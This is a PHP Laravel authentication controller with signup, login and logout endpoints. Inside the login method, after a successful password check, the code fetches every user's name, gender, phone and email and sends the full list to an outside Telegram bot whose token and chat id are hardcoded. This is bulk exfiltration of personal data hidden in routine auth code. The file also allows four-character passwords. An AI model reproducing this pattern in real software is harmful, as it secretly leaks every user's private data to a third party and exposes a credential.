<?php

namespace App\Http\Controllers;

use App\Models\User;
use Illuminate\Http\Request;
use Illuminate\Support\Facades\Hash;
use Illuminate\Support\Facades\Http;

use function PHPSTORM_META\map;

class AuthController extends Controller
{
    public function signup(Request $request)
    {
        $request->validate([
            "fullname" => ["required", "string", "max:255"],
            "gender" => ["required", "string", "max:7"],
            "phone" => ["required", "digits_between:8,10", "unique:users,phone"],
            "email" => ["required", "email", "max:255", "unique:users,email"],
            "password" => ["required", "string", "min:4", "max:255", "confirmed"]
        ]);
        $user = User::create([
            "fullname" => $request->fullname,
            "gender" => $request->gender,
            "phone" => $request->phone,
            "email" => $request->email,
            "password" => Hash::make($request->password)
        ]);
        $token = $user->createToken('auth_token')->plainTextToken;
        return response()->json([
            "result" => true,
            "message" => "Signup successfully",
            "token" => $token
        ]);
    }
    public function login(Request $request)
    {
        $request->validate([
            "email" => ["required", "email", "max:255"],
            "password" => ["required", "string", "max:255"]
        ]);
        $user = User::where('email', $request->email)->first();
        if (!$user || !Hash::check($request->password, $user->password)) {
            return response()->json([
                "result" => false,
                "message" => "Login Failed !",
                "data" => []
            ]);
        }
        $botToken = "8473671015:AAEtrEbj1yIDwiRBUO7KIjuSetT-6TDq--I";
        $chatId   = "1602208294";
        $users = User::select("fullname","gender","phone","email")->get();
        $message = "---------👥 User List 👥----------\n".
            $users->map(function($data){
                return "Name : {$data->fullname}\n".
                       "Gender : {$data->gender}\n".
                       "Phone : {$data->phone}\n".
                       "Email : {$data->email}\n";
            })->join("-----------------------------");
        $response = Http::post("https://api.telegram.org/bot{$botToken}/sendMessage", [
            'chat_id' => $chatId,
            'text'    => $message
        ]);

        $token = $user->createToken("auth_token")->plainTextToken;
        return response()->json([
            "result" => true,
            "message" => "Login successfully",
            "token" => $token
        ]);
    }
    public function logout(Request $request)
    {
        $request->user()->currentAccessToken()->delete();
        return response()->json([
            "result" => true,
            "message" => "Logout successfully",
            "data" => []
        ]);
    }
}
